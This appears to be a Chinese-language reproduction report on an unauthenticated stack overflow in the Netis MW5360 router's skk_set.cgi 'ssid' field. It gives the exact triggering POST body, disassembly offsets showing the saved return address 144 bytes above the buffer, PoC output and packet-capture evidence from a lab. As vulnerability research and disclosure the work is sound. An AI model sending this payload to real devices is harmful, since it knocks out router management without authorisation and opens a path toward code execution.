# VULN-mw5360-09-stkof-wlbase-ssid —— Netis MW5360 V1.0.1.7563 skk_set.cgi wl_base_set/ssid 栈缓冲区溢出（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563（镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞组件：`/bin/netis.cgi`（MIPS32-LE，boa 对 `/cgi-bin/*.cgi` 一律 exec 它），函数 `rep_check`（0x4188f0）
- 类型：CWE-121 栈缓冲区溢出 —— `Base64decode` 把 `ssid` 表单值的解码结果无长度检查地写进
  rep_check() 栈帧里 $fp+0x44 的 0x80 字节缓冲区
- 触发：未认证 `POST /cgi-bin/skk_set.cgi`，表单 `wl_base_set=1`、`wl_idx=0`、
  `ssid` = 400 个 base64 字符（解码为 300 字节）
- 可观察现象（对照 → 触发）：
  - 对照：`wl_base_set=1&wl_idx=0&ssid=`base64("abcdef") → HTTP 200 `["SUCCESS"]`，
    `/var/log/boa.log` 无崩溃记录（只多一行 `----------[wl_base_set=1]----------`）
  - 触发：`ssid` = base64(300 个 `'B'`) → HTTP 200 且 **body 为空**（CGI 中途死掉），
    `/var/log/boa.log` 新增 `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`（二进制自带 segv_handler
    捕获到 SIGSEGV）；随后的 `skk_set.cgi` 请求返回 `["LOCK"]`（崩溃的 CGI 留下了 `/tmp/lock_all.lock`）
  - `boa` 进程本身仍存活（`GET /login.html` → 200），死掉的只是该次 CGI 子进程
- 证据（本目录）：
  - `evidence/VULN-mw5360-09-stkof-wlbase-ssid.pcap` —— 82 帧真实抓包（sha256 见 `evidence/SHA256SUMS`）
  - `poc/vuln-mw5360-09-stkof-wlbase-ssid.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告

CVSS 3.1（按实测：未认证即可触发、单次稳定崩掉 CGI 子进程）：
`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5（High）**
（说明：只计“稳定崩溃”的 A:H；同一溢出可控到保存的 `$ra`（被 0x42424242 覆盖），未进一步验证
代码执行，故不按 C/I 计分也不声称 RCE，见 §7。）

## 2. 前置条件与边界

- 不需要任何会话 Cookie：PoC 全程未带 `Cookie`，请求前用 `skk_get.cgi` 的 `routerState` 确认
  `login_flag=0`（未登录态）。
- 不需要非默认配置：容器出厂 MIB 即可。
- 触发只需三个表单字段：`wl_base_set=1`（让 loop_set 分派到该表项）、`wl_idx=0`（rep_check
  第一件事就是读 `wl_idx`，缺了会直接 `return 0`）、超长 `ssid`（base64 编码，解码后 ≥ 145 字节
  起越界到保存的 `$ra`）。
- 不需要 `wlanBand`/`channel`/`wlanEnabled`：缺省时 rep_check 走 `beqz -> 0x418c3c` 分支，
  仍然会落到 0x418da4 → `get_form_value("ssid")` → `Base64decode`。
- 只影响该次请求的 CGI 子进程：`boa` 仍服务（`/login.html` 200），但 `/tmp/lock_all.lock`
  残留会让后续 skk_set 请求返回 `["LOCK"]`。
- 未验证：真实设备上是否同样；该溢出能否变成可控执行流/RCE（见 §7）。

## 3. 复现环境

- 镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
  （`docker images` 自发现：按 tag `:1.0.1.7563` 取仓库名；镜像命名空间前缀按脱敏规则不写出）
- 固件：`MW5360_V1.0.1.7563.bin`，sha256 `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
  （解包出的厂商 rootfs 原样入镜像；`/bin/netis.cgi` 是保留 argv[0] 的 host wrapper，实际执行
  未改动的 vendor `/bin/netis.cgi.mips`，MIPS32-LE/uClibc，qemu-mipsel-static 11.1.2）
- 容器启动：`docker run -itdP --name <name> <镜像名>`，`docker port <name> 80/tcp` 得宿主端口
- 容器内观测（lab 特有）：需要 `docker exec <name> /hostbin/busybox sh -c "cat /var/log/boa.log"`
  读取 boa 日志里的 segv 记录；真实设备上这一条就是串口/日志里的同一行。PoC 通过
  `docker ps` 按端口反查容器名，属于 lab 辅助步，不代表真实设备需要它。

## 4. 复现步骤（可重跑）

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
# 0) 本机 macOS 的垫片（kit 需要 GNU timeout）
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 起一个全新容器（基线要求：boa.log 里没有 segv，/tmp/lock_all.lock 不存在）
docker run -itdP --name mw5360_mem <镜像名>
PORT=$(docker port mw5360_mem 80/tcp | sed 's/.*://')
# 等健康检查 healthy / /login.html 200

# 2) 手动跑 PoC（可选先验证；跑完容器就处于崩溃后的 LOCK 态，需换新容器再跑）
python3 poc/vuln-mw5360-09-stkof-wlbase-ssid.py --target http://127.0.0.1:$PORT

# 3) 一体化抓包 + 严格验证
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-09-stkof-wlbase-ssid.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-09-stkof-wlbase-ssid \
    --iface lo0 --capture-port $PORT --max-secs 30 --json

# 4) 写报告后，用同一 nonce 复跑（新容器）并回写 MANIFEST
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-09-stkof-wlbase-ssid.py \
    --target http://127.0.0.1:$PORT2 --cve VULN-mw5360-09-stkof-wlbase-ssid \
    --nonce <上一步 nonce> --update-manifest
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-09-stkof-wlbase-ssid.pcap`，82 帧，33.1 KB
- sha256：`dfb077e83ef5ef4aa4dadb6899dc01f3166f42fa747ce23ec1c2a0a719a0f8a4`
- 本次运行 nonce：`RV-866e83f27c800134e3e7631f`（`X-Repro-Nonce` 头，PCAP 原始字节里可检索到，
  repro-verify 已校验）
- 逐流摘要（`tshark -r ... -d tcp.port==56282,http -Y http`）：
  - frame 5: `GET /cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState`
    → frame 25: 200（对照：未登录 `login_flag=0`）
  - frame 34: `POST /cgi-bin/skk_set.cgi`（对照，Content-Length 36：
    `wl_base_set=1&wl_idx=0&ssid=YWJjZGVm`）→ frame 39: 200，body `["SUCCESS"]`
  - frame 48: `POST /cgi-bin/skk_set.cgi`（触发，Content-Length 428：
    `wl_base_set=1&wl_idx=0&ssid=QkJC…`，400 个 base64 字符）→ frame 52: 200，body **为空**
  - frame 62: `POST /cgi-bin/skk_set.cgi`（崩溃后，Content-Length 22：`wl_base_set=1&wl_idx=0`）
    → frame 67: 200，body `["LOCK"]`
  - frame 75: `GET /login.html` → frame 77: 200（5107 字节）
  - 均从 127.0.0.1 临时端口发往 127.0.0.1:56282

### 5.2 关键响应 / 日志

PoC 在抓包 run（同 nonce）复跑时的输出：

```
[PASS] baseline: boa.log has no segv_handler line: segv_count=0
[PASS] unauthenticated context: skk_get routerState login_flag=0 (no cookie sent): HTTP 200 login_flag=0
[PASS] control: wl_base_set=1 & wl_idx=0 & ssid=base64('abcdef') -> ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] control: short ssid adds no segv_handler to boa.log: segv_count 0->0
[PASS] trigger: ssid=base64(300 bytes) does not return ["SUCCESS"] (CGI dies mid-request): HTTP 200 body=''
[PASS] trigger: boa.log records skk_set.cgi segv_handler (SIGSEGV): segv_count 0->1 tail= 17:38:27 ----------[wl_base_set=1]----------- | ./skk_set.cgi(segv_handler+0x40)[0x4071d0]
[PASS] post-crash: next skk_set.cgi request returns ["LOCK"]: HTTP 200 body='["LOCK"]'
[PASS] boa still serving /login.html (only the CGI dies): HTTP 200
REPRO_VERDICT: PASS unauthenticated POST /cgi-bin/skk_set.cgi wl_base_set=1&wl_idx=0&ssid=<400 b64 chars> crashed netis.cgi in rep_check (Base64decode into 0x80 stack buffer at fp+0x44, $ra 144 bytes above): ...
```

崩溃后容器内确认：`/var/log/boa.log` 末尾为 `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`；
`/tmp/lock_all.lock` 存在；`netis.cgi` 子进程已消失、`boa` 仍在。

静态依据（`/bin/netis.cgi.mips`，基址 0x400000，符号来自 .dynsym）：

- `skk_set`（0x419790）→ `loop_set`（0x4193b4）遍历 `CGI_SET_FUNC_MAP`（0x43b2a0，20 字节表项
  `{char *name; handler w1; fn w2; char *w3; arg w4}`）。第 15 项（0x43b3cc）：
  `name="wl_base_set"`，`w1=0x4188f0 (rep_check)`，`w2=0x4183a4`，`w3=NULL`。
- loop_set 对参数里出现名字的表项调用 `w1(params, name)`（jalr @0x4194ec）；w1 返回后调
  `setTblList`（0x419594 → 0x41653c）等。
- `rep_check`（0x4188f0）栈帧 0xd8：`sw $ra, 0xd4($sp)`、`sw $fp, 0xd0($sp)`：
  - 0x418918：`get_form_value(params, "wl_idx")`（字符串 0x427b10）—— 为空直接 return 0
  - 0x418938：`memset($fp+0x44, 0, 0x80)` —— 0x80 字节缓冲区
  - 0x418db8：`get_form_value(params, "ssid")`（字符串 0x427ebc）
  - 0x418dd0：`Base64decode(plt 0x42a370)`，$a0=`$fp+0x44`，$a1=`ssid` 值 —— 无长度检查
  - 0x418e04：`add_syslog(..., "\"ssid\":\"%s\"...", $fp+0x44, ...)`
  - 0x418e18：`lw $ra, 0xd4($sp)` / 0x418e28 `jr $ra`：保存的 `$ra` 在 `$fp+0xd4`
- `0xd4 - 0x44 = 0x90 = 144` 字节：解码结果 ≥ 145 字节就覆盖保存的 `$ra`（以及 0xd0 的保存
  `$fp`）。400 个 base64 字符 → 300 字节 → `$fp+0xd0`/`$fp+0xd4` 被 `0x42424242` 覆盖。
- 二进制自带 `segv_handler`（0x407190）捕获 SIGSEGV 后往 boa 日志打印
  `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`，与实测日志一致。
- 触发前 boa.log 还留下 `----------[wl_base_set=1]----------`（loop_set 处理该表项的日志标记），
  说明分派确实落在 wl_base_set 表项上。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | 无请求 | boa.log 无 segv | segv_count=0 |
| 未登录态 | `GET skk_get.cgi?...routerState` | `login_flag=0` | `login_flag=0` |
| 对照 | `wl_base_set=1&wl_idx=0&ssid=`base64("abcdef") | 200 `["SUCCESS"]`、无崩溃 | 200 `["SUCCESS"]`、segv_count 仍 0 |
| 触发 | `ssid`=base64(300 个 `'B'`) | CGI 崩掉：空 body | 200、空 body |
| 触发证据 | 读 `/var/log/boa.log` | 出现 skk_set 的 segv_handler 行 | `./skk_set.cgi(segv_handler+0x40)[0x4071d0]` |
| 崩溃后状态 | 再发一次普通 skk_set | `["LOCK"]`（锁文件残留） | `["LOCK"]` |
| 服务存活 | `GET /login.html` | 200 | 200 |

判定：同时满足「对照不崩 + 触发稳定 SIGSEGV（日志有 segv_handler 行）+ 崩溃后状态翻转」→ PASS
（`repro-verify.sh` 严格判读，PCAP 含本次 nonce）。

## 7. 没测 / 未成功的部分（如实边界）

- **RCE 未验证**：溢出把保存的 `$ra` 覆盖为 `0x42424242`（`'B'*4`），足以稳定崩溃；但未构造
  可控跳转（需要知道栈/文本基址与可用 gadget，qemu-user 下栈地址随 ASLR 变）。“可控执行流”只
  到“可覆盖 `$ra` 的四字节”为止，未证实能执行任意代码，故 CVSS 只按 A:H 记 7.5。
- **未测真实设备**：只在本 Docker lab（qemu-mipsel-static 11.1.2）上验证；真机上的栈布局、
  NX/ASLR 与是否有看门狗重启未测。
- **未测认证态**：验证的是出厂默认 MIB、无 Cookie 的请求；设置管理员口令后 `skk_set.cgi`
  是否仍无需登录未验证。
- **阈值未精确量化**：已测 6 字节（base64 8 字符）不崩、300 字节崩；精确临界值未逐字节标定
  （静态距离 `0x90 = 144`，含 NUL 需 ≥145 字节解码输出）。
- **未测其它字段**：`wlanBand`/`channel`/`wlanEnabled` 路径只做了静态阅读，没有分别验证是否
  也可溢出（本 PoC 故意不带它们，走缺省分支）。
- 未测 `wl_base_set` 表项 w2（0x4183a4）在正常返回后是否还有别的输入相关的内存风险。

## 8. 参考

- 静态工具：`agents/main_lead/dis2.py`（带符号注释的 MIPS32-LE 反汇编）与 `netis.cgi.dis`
- 同固件其他交付：`REPORT-VULN-mw5360-06-stkof-portfwcheck-ipaddr.md`（skk_set.cgi 另一处栈
  溢出）、`REPORT-VULN-mw5360-07-stkof-quickset-ssid2g.md`（Base64decode 栈溢出）、
  `REPORT-VULN-mw5360-08-stkof-login-password.md`（login.cgi Base64decode 栈溢出）
